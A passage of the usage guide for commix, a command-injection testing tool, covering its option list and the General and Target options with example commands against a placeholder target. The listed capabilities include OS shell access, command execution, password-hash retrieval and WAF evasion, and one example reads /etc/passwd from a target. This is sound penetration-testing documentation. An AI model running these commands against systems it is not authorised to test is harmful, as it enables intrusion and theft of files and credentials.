This guide breaks down every critical option, command, and technique you need to master commix’s full range of features and capabilities.

```
Usage: python commix.py [option(s)]

Options:
  -h                    Show help and exit.
  -hh                   Show advanced help message and exit.

  General:
    These options relate to general matters.

    -v VERBOSE          Verbosity level (0-4, Default: 0).
    --install           Install commix to your system.
    --version           Show version number and exit.
    --update            Check for updates (apply if any) and exit.
    --output-dir=OUT..  Set custom output directory path.
    -s SESSION_FILE     Load session from a stored (.sqlite) file.
    --flush-session     Flush session files for current target.
    --ignore-session    Ignore results stored in session file.
    -t TRAFFIC_FILE     Log all HTTP traffic into a textual file.
    --har=HAR           Log all HTTP traffic into a HAR file.
    --eta               Display for each output the estimated time of arrival.
    --no-truncate       Disable console output truncation.
    --time-limit=TIM..  Run with a time limit in seconds (e.g. 3600).
    --batch             Never ask for user input, use the default behaviour.
    --skip-heuristics   Skip heuristic detection for code injection.
    --codec=CODEC       Force codec for character encoding (e.g. 'ascii').
    --charset=CHARSET   Time-related injection charset (e.g.
                        '0123456789abcdef').
    --check-internet    Check internet connection before assessing the target.
    --answers=ANSWERS   Set predefined answers (e.g. 'quit=N,follow=N').
    --abort-on-empty    Abort data retrieval on empty results.
    --parse-errors      Parse and display shell/interpreter errors from
                        responses.
    -c CONFIG_FILE      Load options from a configuration INI file.
    --save=SAVE_CONFIG  Save options to a configuration INI file.
    --results-file=R..  Store findings of every target to a CSV file.
    --report-json=RE..  Store run results to a JSON file.

  Target:
    This options has to be provided, to define the target URL.

    -u URL, --url=URL   Target URL.
    --url-reload        Reload target URL after command execution.
    -l LOGFILE          Parse target from HTTP proxy log file.
    -m BULKFILE         Scan multiple targets given in a textual file.
    -r REQUESTFILE      Load HTTP request from a file.
    --crawl=CRAWLDEPTH  Crawl the website starting from the target URL
                        (Default: 1).
    --crawl-exclude=..  Regexp to exclude pages from crawling (e.g. 'logout').
    --second-url=SEC..  Resulting page URL searched for second-order response.
    --second-req=SEC..  Load second-order HTTP request from file.
    --scope=SCOPE       Regexp to filter targets (e.g.
                        '(www)?\.target\.(com|net|org)').
    --forms             Parse and test forms on target URL (requires '--
                        crawl').
    -x SITEMAP_URL      Parse target(s) from remote sitemap(.xml) file.
    --method=METHOD     Force usage of given HTTP method (e.g. 'PUT').

  Request:
    These options can be used to specify how to connect to the target URL.

    -d DATA, --data=..  Data string to be sent through POST.
    --host=HOST         HTTP Host header.
    --referer=REFERER   HTTP Referer header.
    --user-agent=AGENT  HTTP User-Agent header.
    --random-agent      Use a randomly selected HTTP User-Agent header.
    --mobile            Imitate smartphone through HTTP User-Agent header.
    --param-del=PDEL    Set character for splitting parameter values.
    --cookie=COOKIE     HTTP Cookie header.
    --load-cookies=L..  File containing cookies in Netscape/wget format.
    --live-cookies=L..  Live cookies file used for loading up-to-date values.
    --cookie-del=CDEL   Set character for splitting cookie values.
    --http1.0           Force requests to use the HTTP/1.0 protocol.
    -H HEADER, --hea..  Extra header (e.g. 'X-Forwarded-For: 127.0.0.1').
    --headers=HEADERS   Extra headers (e.g. 'Accept-Language: fr\nETag: 123').
    --proxy=PROXY       Use a proxy to connect to the target URL.
    --tor               Use the Tor network.
    --tor-port=TOR_P..  Set Tor proxy port (Default: 8118).
    --tor-type=TOR_T..  Set Tor proxy type (HTTP (default), SOCKS4 or SOCKS5).
    --check-tor         Check to see if Tor is used properly.
    --auth-url=AUTH_..  Login panel URL.
    --auth-data=AUTH..  Login parameters and data.
    --auth-type=AUTH..  HTTP authentication type (Basic, Digest, Bearer).
    --auth-cred=AUTH..  HTTP authentication credentials (e.g. 'admin:admin').
    --abort-code=ABO..  Abort on (problematic) HTTP error code(s) (e.g. 401).
    --ignore-code=IG..  Ignore (problematic) HTTP error code(s) (e.g. 401).
    --force-ssl         Force usage of SSL/HTTPS.
    --chunked           Use HTTP chunked transfer encoded (POST) requests.
    --proxy-file=PRO..  Load proxy list from a file.
    --proxy-freq=PRO..  Requests between change of proxy from a given list.
    --proxy-cred=PRO..  Proxy authentication credentials (name:password).
    --ignore-proxy      Ignore system default proxy settings.
    --ignore-redirects  Ignore redirection attempts.
    --ignore-timeouts   Ignore connection timeouts.
    --randomize=RAND..  Randomly change value for given parameter(s).
    --retry-on=RETRY..  Retry request on regexp matching content (e.g.
                        'drop').
    --preprocess=PRE..  Use given script(s) for preprocessing (request).
    --postprocess=PO..  Use given script(s) for postprocessing (response).
    --safe-url=SAFE_..  URL address to visit frequently during testing.
    --safe-post=SAFE..  POST data to send to a safe URL.
    --safe-req=SAFE_..  Load safe HTTP request from a file.
    --safe-freq=SAFE..  Regular requests between visits to a safe URL.
    --csrf-token=CSR..  Parameter used to hold anti-CSRF token.
    --csrf-url=CSRF_..  URL address to visit for extraction of anti-CSRF
                        token.
    --csrf-method=CS..  HTTP method to use during anti-CSRF token page visit.
    --csrf-data=CSRF..  POST data to send during anti-CSRF token page visit.
    --csrf-retries=C..  Retries for anti-CSRF token retrieval (default 0).
    --param-encoding..  Encoding a parameter's value is carried in (e.g.
                        'addr=base64').
    --skip-urlencode    Skip URL encoding of payload data.
    --skip-xmlencode    Skip safe encoding of payload data for SOAP/XML.
    --timeout=TIMEOUT   Seconds to wait before timeout connection (Default:
                        30).
    --retries=RETRIES   Retries when the connection timeouts (Default: 3).
    --delay=DELAY       Seconds to delay between each HTTP request.
    --jitter=JITTER     Seconds of random variation added to '--delay'.
    --drop-set-cookie   Ignore Set-Cookie header from response.

  Enumeration:
    These options can be used to enumerate the target host.

    --all               Retrieve everything.
    --current-user      Retrieve current user name.
    --hostname          Retrieve current hostname.
    --is-root           Check if the current user have root privileges.
    --is-admin          Check if the current user have admin privileges.
    --sys-info          Retrieve system information.
    --users             Retrieve system users.
    --passwords         Retrieve system users password hashes.
    --privileges        Retrieve system users privileges.
    --ps-version        Retrieve PowerShell's version number.

  File access:
    These options can be used to access files on the target host.

    --file-read=FILE..  Read a file from the target host.
    --file-write=FIL..  Write to a file on the target host.
    --file-dest=FILE..  Host's absolute filepath to write to.

  Modules:
    These options can be used increase the detection and/or injection
    capabilities.

    --module=MODULE     Use a specific injection module.

  Optimization:
    These options can be used to optimize the performance.

    -o                  Turn on all optimization switches.
    --no-keep-alive     Disable persistent HTTP(s) connections (Keep-Alive).
    --threads=THREADS   Max number of concurrent HTTP requests (default 1, max
                        10).

  Injection:
    These options can be used to specify which parameters to inject and to
    provide custom injection payloads.

    -p TEST_PARAMETER   Testable parameter(s).
    --skip=SKIP_PARA..  Skip testing for given parameter(s).
    --param-exclude=..  Regexp to exclude parameters from testing (e.g.
                        'ses').
    --param-filter=P..  Select testable parameter(s) by place (e.g. 'POST').
    --suffix=SUFFIX     Injection payload suffix string.
    --prefix=PREFIX     Injection payload prefix string.
    --technique=TECH    Specify injection technique(s) to use.
    --type=TYPE         Specify injection type(s) to use.
    --eval=LANG         Test for code injection (e.g. 'php').
    --skip-technique..  Specify injection technique(s) to skip.
    --test-filter=TE..  Test only the given payload boundaries (e.g. ';').
    --test-skip=TEST..  Skip the given payload boundaries (e.g. '%0a').
    --oob               Use an out-of-band (OAST) channel over HTTP(S).
    --oob-server=OOB..  Self-hosted interactsh server to use.
    --oob-token=OOB_..  Auth token for the out-of-band server.
    --oob-transport=..  Client the target reaches the out-of-band server with
                        (e.g. 'dns', 'curl').
    --oob-scheme=OOB..  Scheme the target reaches the out-of-band server on
                        ('http' or 'https').
    --oob-poll=OOB_P..  Seconds between out-of-band server polls (Default: 5).
    --oob-timeout=OO..  Seconds to wait for an interaction (Default: 15).
    --maxlen=MAXLEN     Set the max length of output for time-related
                        injection techniques (Default: 10000 chars).
    --time-sec=TIMESEC  Seconds to delay the OS response.
    --tmp-path=TMP_P..  Set the absolute path of web server's temp directory.
    --web-root=WEB_R..  Set the web server document root directory (e.g.
                        '/var/www').
    --interpreter=IN..  Construct detection and exploitation payloads using an
                        alternative interpreter (e.g. 'Python') instead of
                        native OS shell syntax.
    --os-cmd=OS_CMD     Execute a single operating system command.
    --os-shell          Prompt for a command shell.
    --os=OS             Force back-end operating system (e.g. 'Windows' or
                        'Unix-like').
    --proof             Prove exploitation of the detected injection point(s).
    --tamper=TAMPER     Use given script(s) for tampering injection data.
    --msf-path=MSF_P..  Set a local path where metasploit is installed.

  Detection:
    These options can be used to customize the detection phase.

    --level=LEVEL       Level of tests to perform (1-3, Default: 1).
    --skip-calc         Skip the mathematic calculation during the detection
                        phase.
    --skip-empty        Skip testing the parameter(s) with empty value(s).
    --skip-static       Skip testing the parameter(s) that do not appear to be
                        dynamic.
    --text-only         Compare pages based only on their textual content.
    --disable-stats     Disable the statistical model for detecting the delay.
    --failed-tries=F..  Set a number of failed injection tries, in file-based
                        technique.
    --smart             Perform thorough tests only if positive heuristic(s).

  Miscellaneous:
    --ignore-depende..  Ignore all required third-party library dependencies.
    --list-tampers      Display list of available tamper scripts.
    --alert=ALERT       Run host OS command(s) when injection point is found.
    --no-logging        Disable logging to a file.
    --cleanup           Clean up the target from files commix left on it.
    --purge             Safely remove all content from commix data directory.
    --unstable          Adjust options for unstable connections.
    --skip-waf          Skip heuristic detection of WAF/IPS protection.
    --offline           Work in offline mode.
    --wizard            Simple wizard interface for beginner users.
    --disable-coloring  Disable console output coloring.
```
---

Below is an exhaustive breakdown of all options and switches together with examples.

# General options

These options control the overall behavior of the tool, such as managing sessions, setting verbosity levels, controlling output formats, and configuring global runtime parameters. Use these to customize how commix interacts with the target and how it reports results.

### Show help message
Switch: `-h`

Display the general help message with usage syntax and a categorized list of all available options. Useful for quick reference or to explore the full range of features and switches. Typically the first step when getting familiar with the tool or verifying available flags before launching an attack.

```bash
python commix.py -h
```

### Show advanced help message
Switch: `-hh`

This switch prints every option commix accepts, grouped as in the sections below. The `-h` switch prints only the options a first run is usually made of, so that the list stays readable; `-hh` is the one to reach for when looking for something specific.

```bash
python commix.py -hh
```

### Output verbosity
Option: `-v VERBOSE`

This option increases the verbosity level, providing progressively deeper insights into the tool’s internal processes. It is invaluable for troubleshooting, debugging, and gaining a clear understanding of each step commix takes during testing.

**Verbosity levels:**
- `0`: Displays only essential information and high-level results. Ideal for routine scans where you want concise output without additional debug details.
- `1`: Enables simple debugging information including key events and warnings. Useful for identifying general issues without overwhelming detail.
- `2`: In addition to level `1` output, shows all HTTP requests sent by commix. This allows you to verify exactly what data and headers are being transmitted to the target server.
- `3`: Extends level `2` by also displaying HTTP response headers received from the server. This helps to analyze server behavior, headers, cookies, redirects, and error codes during testing.
- `4`: Provides the most comprehensive output, including complete HTTP request and response bodies. This level is essential for in-depth debugging, allowing you to inspect payloads, server responses, and data exchange in detail to troubleshoot complex injection points or server issues.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" -v3
```

### System-wide installation
Switch: `--install`

This option installs commix system-wide, making it accessible globally from any location on your system. It is especially useful if you plan to use commix regularly and want to integrate it into your long-term penetration testing toolkit. By installing commix, you streamline workflow and avoid needing to run it from its local directory each time.

> [!NOTE]
> - This option requires administrator privileges to install correctly system-wide.
> - After installation, you can invoke commix simply using `commix` from any terminal session.

```bash
sudo python commix.py --install
```

If the above method doesn’t work, you can manually clone the official commix repository and install it using Python’s standard setup script. This approach gives you direct access to the latest source code and provides a flexible installation process.

```bash
git clone https://github.com/commixproject/commix.git
cd commix
sudo python setup.py install
```

> [!NOTE]
> - This method downloads the most recent source code and installs commix system-wide.
> - Administrator privileges are required to place files in system directories and create executable launcher scripts.
> - After installation, you can run `commix` from any terminal session without specifying its full path.
> - To avoid permission issues or keep commix isolated, consider installing it inside a Python virtual environment instead.

### Display current version
Switch: `--version`

This option displays the currently installed version of commix. It is useful for verifying that the tool has been correctly installed and for determining whether you're running the latest version. Use this before a scan to ensure compatibility, access to the latest features, and to avoid bugs fixed in newer releases.

> [!NOTE]
> - Helps confirm successful installation.
> - Useful for troubleshooting and when reporting issues, as version information is often required.

```bash
python commix.py --version
```

### Update to latest development version
Switch: `--update`

This option ensures that you are using the most up-to-date exploit techniques and features. Keeping the tool updated improves detection accuracy and allows you to leverage the latest security research.

> [!NOTE]
> - This option requires that commix was installed via `git clone` from the official repository. The update mechanism uses `Git` to fetch and apply the latest commits. 
> - If you are running commix from a static release package (such as a `ZIP` archive), the `--update` switch will not function properly, and you will need to manually download newer versions.

```bash
python commix.py --update
```

### Set custom output directory path
Option: `--output-dir=OUTDIR`

This option allows you to define a custom directory for storing session data, result files, and logs generated during a scan. By default, commix saves these files in a subdirectory named output within the current working directory. Using this option improves file organization - especially when handling multiple targets or running scans in different environments - by directing results to a location of your choice.

> [!NOTE]
> - The specified directory will be created if it doesn't exist.
> - Useful for keeping scan data centralized, especially when automating or logging multiple engagements.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --output-dir="/tmp/commix_reports"
```

### Resume from stored session data
Option: `-s SESSION_FILE`

This option allows you to load a previously saved session from a `.sqlite` file. Commix creates and maintains persistent session files for each scan, storing valuable information such as detected injection points, tested parameters, scan progress, and what was worked out about the target itself - its operating system and hardware platform - so a resumed scan does not ask the target again. By specifying this option, you can resume a scan exactly where it left off - saving time, avoiding redundant testing, and enabling deeper follow-up analysis. This is particularly useful when working on long assessments or revisiting targets at a later stage. You may also provide a custom file path if you're organizing session data for multiple targets in a central location.

> [!NOTE]
> - Sessions are automatically saved in the `.output/` directory - unless a custom path is specified.
> - Combine with `--output-dir` for streamlined session and result management.
> - Use `--ignore-session` if you want to temporarily skip loading a session without deleting it.
> - A resumed finding replays the payload that was stored, so the values that payload was built
>   around - the document root, the temporary directory, the interpreter and the delay - are the
>   stored ones. Passing a different `--web-root`, `--tmp-path`, `--interpreter` or `--time-sec`
>   is reported rather than silently applied; `--flush-session` re-tests with the new values.

```bash
python commix.py -s session_data.sqlite
```

### Flush stored session data
Switch: `--flush-session`

This option deletes all previously stored session data for the target, ensuring that the current scan starts fresh without interference from cached results. Session files in commix store discovered injection points, tested parameters, payload results, and more. 

It can be useful when:
- You suspect the session data is outdated or corrupted
- You want to rerun a scan from scratch with new options
- You’ve updated commix and want to avoid compatibility issues with older session files

By using this option, commix removes the corresponding `.sqlite` file and regenerates it from the beginning of the scan.

> [!NOTE]
> - Use `--flush-session` cautiously, as it clears all stored session data and forces commix to perform fresh scans from scratch.  
> - Use `--ignore-session` instead if you want to temporarily bypass session loading without deleting data.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --flush-session
```

### Ignore stored session data
Switch: `--ignore-session`

This option tells skips loading previously saved session data but does not delete it, allowing temporary fresh scans without losing history. Unlike `--flush-session`, which permanently deletes stored data, `--ignore-session` simply bypasses it for the current run - leaving the session file intact for future use.

It can be useful when:
- You suspect previous session results are outdated or no longer reliable
- You want to test new parameters or techniques without losing historical data
- You need to revalidate a finding without interference from cached results

> [!NOTE]
> - Use `--flush-session` if you want to fully erase session data.
> - Helpful in scenarios where repeat testing is necessary but session data may skew results.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-session
```

### Log all HTTP traffic into a textual file 
Option: `-t TRAFFIC_FILE`

This option records all raw HTTP traffic - including full request and response data - into the specified file. By preserving complete HTTP exchanges, this log helps validate findings, trace behavior, and document the exploitation process with forensic accuracy. 

It can be useful for:
- Post-exploitation analysis
- Bug bounty or vulnerability disclosure reports
- Keeping a record of what was sent and what came back
- Reproducing exploitation steps during reviews or testing

> [!NOTE]
> - Log files may include sensitive data such as cookies or credentials - store them securely.
> - Combine with `-v` to enhance live debugging while capturing permanent records.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" -t traffic_log.txt
```

### Log all HTTP traffic into a HAR file
Option: `--har=HAR`

This option records the same traffic as `-t`, in the HTTP Archive format that proxies, browsers and request runners already read. Where the textual log is written to be read by a person, one exchange after another, this one is written as data: each request commix sent, with its method, URL, headers, body and query, paired with the status, headers, body and timing of the answer it was given.

That makes a run's traffic something the rest of the toolchain can act on rather than transcribe. A HAR file can be imported into an intercepting proxy to replay or edit a request, opened in a browser's network panel, diffed against an earlier run, or filtered with any of the tools that already speak the format - so confirming a finding, or handing one over, does not mean reconstructing the request by hand.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --har=traffic.har
```

> [!NOTE]
> - The file is written when the run ends, and it holds the payloads that were sent - store it as securely as the textual log.
> - A response body that is not text (an image, or a page in another encoding) is stored base64-encoded, so that what the target returned can still be reproduced from the file.
> - The two headers the HTTP client fills in for itself, `Host` and `Content-Length`, are recorded with the request even though commix does not set them, because a replay needs them.

### Display the estimated time of arrival
Switch: `--eta`

This switch shows a progress bar while the output of a command is being retrieved, along with how much of it is left and how long the rest is expected to take. It is meant for the time-related techniques, where the answer arrives one character at a time and a long retrieval otherwise gives no sign of how far along it is.

> [!NOTE]
> - The estimate is taken from how long the characters retrieved so far have taken, and is eased into rather than jumping, so a single slow character does not swing it.
> - The bar is drawn only where there is a terminal to draw on. Output redirected to a file or a pipe is left clean.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --technique=t --eta
```

### Disable console output truncation
Switch: `--no-truncate`

By default, a long retrieved value is shortened on the console so that a single answer does not fill the screen; the full value is still written to the output files. This switch turns that shortening off and prints what was retrieved in full.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --file-read="/etc/passwd" --no-truncate
```

### Store run results to a JSON file

Option: `--report-json=REPORT_JSON`

This option writes the results of the run to a JSON file: the targets tested, the injection points identified, the technique and payload behind each finding, the commands executed, and whether a WAF/IPS was met along with the evasion used against it. Unlike the textual log, the output is machine-readable, so it can be consumed by CI pipelines, dashboards, or reporting scripts without parsing terminal text.

Every identified injection point also carries a `curl` command that reproduces it, so the finding can be confirmed, handed over or retested after a fix without running commix again. The same command is written to the textual log. Where the request cannot be reproduced exactly - a body sent chunked, or a cookie that was read live and has since changed - what the command leaves out is stated beside it.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --report-json=results.json
```

### Store findings of every target to a CSV file
Option: `--results-file=RESULTS_FILE`

This option keeps one line per injection point found, in a CSV file that every target tested in a run is appended to: the target URL, the place and the parameter the point was found at, the techniques that answered through it, and what kind of injection each was. Where `--report-json` describes one run in full, this describes many runs in one column layout - which target, where, and how.

A run working through several targets - a list given with `-m`, a crawl, a page of forms, a sitemap, a request log holding more than one request - is given the file whether or not this option names one, since the answer such a run is started for is exactly which of its entries were vulnerable. Left unnamed, it is called after the time the run started and written beside the run's other output. A single target has a log of its own and is not given one.

A row stands for a parameter rather than for a finding, so a parameter reached by more than one technique is one line with the technique letters together, the same letters `--technique` uses. A finding made by a module has no such letter, since a module is not one of the techniques that option chooses between, and is named in words instead.

The file is added to rather than replaced, so the same file can collect the results of several runs - a list of targets today and another tomorrow end up in one sheet, ready to be sorted, filtered or handed over.

```bash
python commix.py -m targets.txt --results-file=findings.csv --batch
```

```
Target URL,Place,Parameter,Technique(s),Note(s)
http://www.target.com/vuln.php?addr=1,GET,addr,RT,Blind command injection; Classic command injection
http://www.target.com/blind.php?addr=1,GET,addr,T,Blind command injection
```

### Set time limit for the scan to complete
Option: `--time-limit=SECONDS`

This option sets a hard time limit for how long commix is allowed to run, specified in seconds. Once the specified duration is reached, commix will forcibly stop the scan - regardless of its current progress. It is particularly useful in automated environments (e.g., CI/CD pipelines), where it's critical to prevent long-running scans from delaying or blocking build processes.

> [!NOTE]
> - Use this to enforce predictable scan durations during scheduled assessments or integration testing.
> - Combine with `--delay` or `--technique` to better manage the scan's depth and performance within the time limit.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --time-limit=1800
```

### Act in non-interactive mode
Switch: `--batch`

This option runs commix in fully non-interactive mode, automatically selecting default responses to any prompts or confirmations during the scan. It is ideal for automation, scripting, and headless environments where manual input is unavailable or impractical. Using this option enables smooth, unattended execution of scans - making commix suitable for integration into automated testing pipelines, scheduled jobs, or batch operations.

> [!NOTE]
> - Be aware that some decisions will default automatically, which may affect scan behavior.
> - Combine with logging or verbose options to capture details during unattended runs.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --batch 
```

### Skip heuristic detection during the scan
Switch: `--skip-heuristics`

This option disables heuristic detection during the scan, which can speed up the process but might cause some vulnerabilities to be overlooked. It is particularly useful when you want to manually specify parameters or focus on very specific behaviors, enabling more targeted and efficient testing.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-heuristics
```

### Force specific codec on each request
Option: `--codec=CODEC`

This option forces commix to use a specific codec (i.e. character encoding) when sending HTTP requests. It is particularly useful when targeting applications that utilize non-standard or legacy encodings, ensuring payloads are correctly encoded and interpreted by the server.

> [!NOTE]
> - Without this option, commix reads a page in the character encoding that page declares for itself,
>   so a target that answers in a legacy encoding is read correctly without being told to.
> - A declared encoding is only a claim, and it is acted on only where being wrong about it costs
>   nothing but the accented characters. A page claiming one of the wide encodings (e.g. `UTF-16`)
>   while serving something else would be read as gibberish, so those are left alone.
> - This option outranks whatever the page declares, for a target whose declaration is wrong.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --codec="utf-8"
```

### Specify custom set of characters
Option: `--charset=CHARSET`

This option allows you to specify a custom set of characters for use in timing delay injection payloads. It is particularly helpful for bypassing input filters, Web Application Firewalls (WAFs), or other security mechanisms that block or sanitize certain characters. By tailoring the character set, commix can better adapt its payloads to the target’s input constraints, improving the chances of successful exploitation in restrictive environments.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --charset="0123456789abcdef"
```

### Check internet access before scanning
Switch: `--check-internet`

This option verifies whether the system has an active internet connection before starting a scan. It is primarily used to ensure that dependencies, update checks, or external integrations can function properly during the assessment.

```bash
python commix.py --check-internet
```

### Predefine answers to interactive questions
Option: `--answers=ANSWERS`

This option enables automation by predefining responses to commix’s interactive prompts. It allows you to control decision points during the scan - such as whether to follow redirects, apply specific techniques, or proceed with detected injection points - without requiring manual input. This is especially useful for scripting, batch scanning, or CI/CD integrations.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --answers="quit=N,follow=N"
```

### Abort data retrieval on empty results
Switch: `--abort-on-empty`

This option stops retrieving an execution output as soon as it turns out to be empty, instead of probing for the remaining characters. On time-related techniques every character costs several requests, so aborting early avoids spending them on output that is not there.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --abort-on-empty
```

### Parse shell and interpreter errors from the response
Switch: `--parse-errors`

A target that hands the value to a shell, or evaluates it as code, and then shows what came back will sometimes show what the shell or the interpreter thought of it: `sh: 1: whoami;: not found`, a syntax error naming the token it stopped at, `'whoami' is not recognized as an internal or external command`, or the `Parse error` PHP printed instead of running anything. This switch reads those out of each response and prints them as they are seen, each distinct message once rather than once per request.

What makes them worth reading is not the text but what it proves. Neither a shell nor an interpreter complains about something it was never given, so a page saying any of this has taken what it was sent and failed to make sense of it - which is a different answer from a parameter that never reached either, and the two are otherwise indistinguishable from the outside. A run that ends without a finding says so on its own where errors like these were seen, whether or not this switch was given; the switch is what shows their wording, which is usually enough to say which separator or quoting the payload needed.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --parse-errors
```

### Save options to a configuration INI file
Option: `--save=SAVE_CONFIG`

This option writes the options the run was given to an INI file, grouped into the same sections the help lists them under. With 150-odd options to choose from, the set that suits a particular target, engagement or pipeline is worth keeping rather than reassembling on the command line each time.

The file is written once the command line has been checked over, so a profile is never made out of one that would not have run.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --level=3 --technique=RT --random-agent --save=profile.ini
```

### Load options from a configuration INI file
Option: `-c CONFIG_FILE`

This option reads back a file written by `--save` and runs with what it holds. Anything also given on the command line wins over the file, which is what lets a profile stand for the settled part of a run while the target, or whatever else is being varied, is still given directly.

```bash
python commix.py -c profile.ini --url="http://www.target.com/other.php?addr=1"
```

> [!NOTE]
> - The file is an ordinary INI file and can be written or edited by hand; an option name it carries that this version does not have is reported and ignored, rather than ending the run.
> - A value that is merely the option's own default carries nothing, so editing a profile down to the few lines that matter is enough.

> **Note**: Most applications never show them. A command run through `exec()` or `shell_exec()` gives back what it printed on standard output, while the shell's diagnostics go to the server's error log - so these messages reach the page only where the application redirects them into its output, or where the language itself reports the failure.

---

# Target options

Target options specify the URL or application entry point for testing, including parameters to test, HTTP methods, and ways to define injection points explicitly. They also include options for specifying data to be sent to the server, such as POST data or HTTP headers.

### Target URL
Option: `-u URL`, `--url=URL`

This option is the main entry point for commix to begin injection testing. You must specify a URL that includes parameters potentially vulnerable to command injection. It supports both HTTP and HTTPS URLs. This option is mandatory unless the target is defined through alternative methods such as log files or bulk input files.

> [!NOTE]
> - A fragment (e.g. `#section`) is ignored, with a warning, since it never leaves the browser and a payload placed after it would not reach the target.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1"
```

### Reload target URL (on each request)
Switch: `--url-reload`

This option helps when the application state changes after each injection attempt, ensuring that commix works with a fresh session or page state every time. It is especially useful for applications that reset parameters or session data on each request, maintaining consistent testing conditions.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --url-reload
```

### Parse target(s) from proxy log file
Option: `-l LOGFILE`

This option allows scanning multiple URLs gathered from a proxy log without manually specifying them individually. The log file should contain standard HTTP requests intercepted during a proxy session, enabling automated batch testing of all captured targets.

Both a textual export, whose entries are delimited by rows of `=`, and an XML history, whose requests are stored base64-encoded, are recognized. Every request found is tested in turn, carrying its own method, headers, cookies and body. The responses recorded beside the requests are ignored, as are requests for static files, and requests reaching the same endpoint with the same parameters are tested once.

Use `--scope` to keep only the targets that are within scope of the assessment.

```bash
python commix.py -l proxy.log
```

### Load multiple targets enlisted in a file
Option: `-m BULKFILE`

This option makes commix scan each URL sequentially, making it ideal for bulk testing or automation across multiple targets. It saves time by running scans against several endpoints automatically, without requiring manual input for each one.

```bash
python commix.py -m targets.txt
```

> [!NOTE]
> Where a run has more than one target to get through - a list given here, a crawl, a page of forms, a sitemap, or a request log holding several requests - each injection point found is reported and then asked about before anything is done with it:
>
> ```
> Do you want to exploit this injection point? [Y/n]
> ```
>
> Answering no leaves the finding recorded - in the log, in the CSV that such a run keeps, and in a `--report-json` report - and moves on to the next target without opening a shell, running `--os-cmd` or enumerating anything. It is asked only where there is another target waiting; a run pointed at one target does not stop to ask about it.

### Load HTTP request from a file
Option: `-r REQUESTFILE`

This option is useful for complex requests that cannot be easily specified on the command line, such as those with custom headers, cookies, or POST data. The request file must contain the full raw HTTP request exactly as it is sent to the server, allowing precise replay and testing.

A file holding more than one request is also accepted, in which case every request it describes is tested in turn, exactly as with `-l`.

```bash
python commix.py -r request.txt
```

### Crawl website starting from target URL
Option: `--crawl=CRAWLDEPTH`

This option automatically crawls the target website starting from the specified URL to discover additional URLs for testing. The crawling depth controls how many link levels the spider follows (default is `1`). It is useful for uncovering hidden or dynamically generated URLs that may be vulnerable to command injection.

> [!NOTE]
> - Higher crawl depths can significantly increase scan duration and server load.
> - Use option `--crawl-exclude` to optimize crawling and avoid irrelevant pages.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --crawl=2
```

### Exclude pages from website crawling
Option: `--crawl-exclude=REGEX`

This option lets you exclude pages from crawling by specifying a regular expression. For example, to skip all pages containing the keyword `logout` in their paths, you can use `--crawl-exclude=logout`. This helps focus the scan on relevant areas and avoid undesired URLs.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --crawl-exclude="logout"
```

### Read the result from a second-order page
Option: `--second-url=URL`

A target that stores what it is given and runs it somewhere else - a queue, a log viewer, an admin page - answers the injected request with nothing at all. This option names the page where the result shows up, so that the answer is looked for there instead of in the response to the payload.

> [!NOTE]
> - The page is fetched after every payload, so the run costs roughly twice the requests it otherwise would.
> - Where the second-order page needs more than a plain `GET` - a method, headers or a body of its own - use `--second-req` instead.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --second-url="http://www.target.com/log.php"
```

### Load the second-order request from a file
Option: `--second-req=FILE`

This option does what `--second-url` does, for a second-order page that cannot be reached with a plain `GET`. The file holds a raw HTTP request - method, headers and body - of the kind a proxy writes out, and that request is the one sent to read the result.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --second-req="/tmp/second.txt"
```

### Filter targets by scope
Option: `--scope=REGEX`

This option restricts testing to the targets whose URL matches a given regular expression, which is applied case-insensitively. It is useful whenever a run produces more targets than intended - a proxy log spanning every host that was browsed, a bulk file, a piped list of targets, or a crawl - and only some of them are within the engagement's scope. Targets left out are reported once, before testing begins.

The filter applies to targets parsed with `-l` and `-r`, to those provided with `-m` or through piped `stdin`, and to those discovered while crawling. A target given directly with `-u` is always tested, since it was named explicitly.

```bash
python commix.py -l burp.log --scope="(www)?\.target\.(com|net|org)"
```

### Test HTML forms

Switch: `--forms`

This option parses HTML forms found during crawling and tests their input fields for command injection. It requires the `--crawl` option to discover and test forms on the target website.

```bash
python commix.py --url="http://www.target.com/" --crawl=2 --forms
```

### Scan URLs from `sitemap.xml` 
Option: `-x SITEMAP_URL`

This option allows commix to efficiently gather all URLs listed in the `sitemap.xml` file for scanning. This often provides comprehensive coverage of the entire application structure, improving the chances of identifying vulnerabilities across all accessible endpoints.

```bash
python commix.py -x http://www.target.com/sitemap.xml
```

### Force HTTP method usage
Option: `--method=METHOD`

By default, commix attempts to determine and use the most appropriate HTTP method for interacting with the target (typically `GET` or `POST`). However, some applications may require or behave differently with other methods such as `PUT`, `DELETE`, `PATCH`, or even less common ones like `OPTIONS` or `HEAD`. This option allows you to override the default behavior and explicitly set the HTTP method commix should use in its requests. This can be essential for testing non-standard endpoints, RESTful APIs, or custom HTTP behavior that depends on specific verbs. 

It can be useful when:
- The endpoint accepts input only via a specific method not auto-selected by commix.
- You want to test whether different methods are treated inconsistently or introduce vulnerabilities (e.g., `PUT` vs `POST`).

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1" --method="PUT"
```

---

# Request options

